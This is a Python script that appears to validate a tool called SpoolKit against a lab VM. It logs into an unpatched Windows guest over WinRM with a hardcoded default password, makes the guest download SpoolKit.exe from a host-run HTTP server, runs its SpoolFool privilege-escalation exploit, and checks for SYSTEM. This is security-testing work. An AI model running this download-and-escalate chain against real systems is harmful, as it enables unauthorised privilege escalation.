#!/usr/bin/env python3
"""End-to-end SpoolFool validation against SF1 (unpatched Win10 LTSC 2021, 19044.1288).
Discovers SF1's IP, deploys SpoolKit.exe, runs detection + --exploit spoolfool, and
reports whether SYSTEM was reached."""
import http.server
import os
import socketserver
import subprocess
import threading

import winrm

HERE = os.path.dirname(os.path.abspath(__file__))
USER = 'admin'
PASS = os.environ.get('SPOOLKIT_PASS', 'Passw0rd!')


def sf1_ip():
    out = subprocess.run(['sudo', 'virsh', 'domifaddr', 'SF1'],
                         capture_output=True, text=True).stdout
    for line in out.splitlines():
        if 'ipv4' in line:
            return line.split()[-1].split('/')[0]
    return None


def main():
    ip = sf1_ip()
    if not ip:
        print('[-] SF1 has no IP yet')
        return 1
    print(f'[+] SF1 IP = {ip}')

    socketserver.TCPServer.allow_reuse_address = True
    httpd = socketserver.TCPServer(('0.0.0.0', 8000), http.server.SimpleHTTPRequestHandler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()

    s = winrm.Session(f'http://{ip}:5985/wsman', auth=(USER, PASS), transport='ntlm')
    print('[+] uploading SpoolKit.exe ...')
    s.run_ps('Invoke-WebRequest http://192.168.122.1:8000/SpoolKit.exe -OutFile C:\\\\SpoolKit.exe | Out-Null')

    print('\n=== DETECTION ===')
    r = s.run_ps('C:\\SpoolKit.exe --machine 2>&1 | Out-String')
    det = r.std_out.decode(errors='replace')
    print(det)
    # key checks
    print('A4 SpoolFool verdict:', 'VULNERABLE' if 'A4' in det and 'VULNERABLE' in det else 'CHECK OUTPUT')

    print('\n=== EXPLOIT (spoolfool) ===')
    r = s.run_ps('C:\\SpoolKit.exe --exploit spoolfool --command "whoami" 2>&1 | Out-String')
    exp = r.std_out.decode(errors='replace')
    print(exp)
    if 'nt authority\\system' in exp.lower() or 'nt authority' in exp.lower():
        print('\n[+] SPOOLFOOL -> SYSTEM CONFIRMED')
        rc = 0
    else:
        print('\n[-] SYSTEM not reached; inspect output above')
        rc = 1

    httpd.shutdown()
    return rc


if __name__ == '__main__':
    raise SystemExit(main())
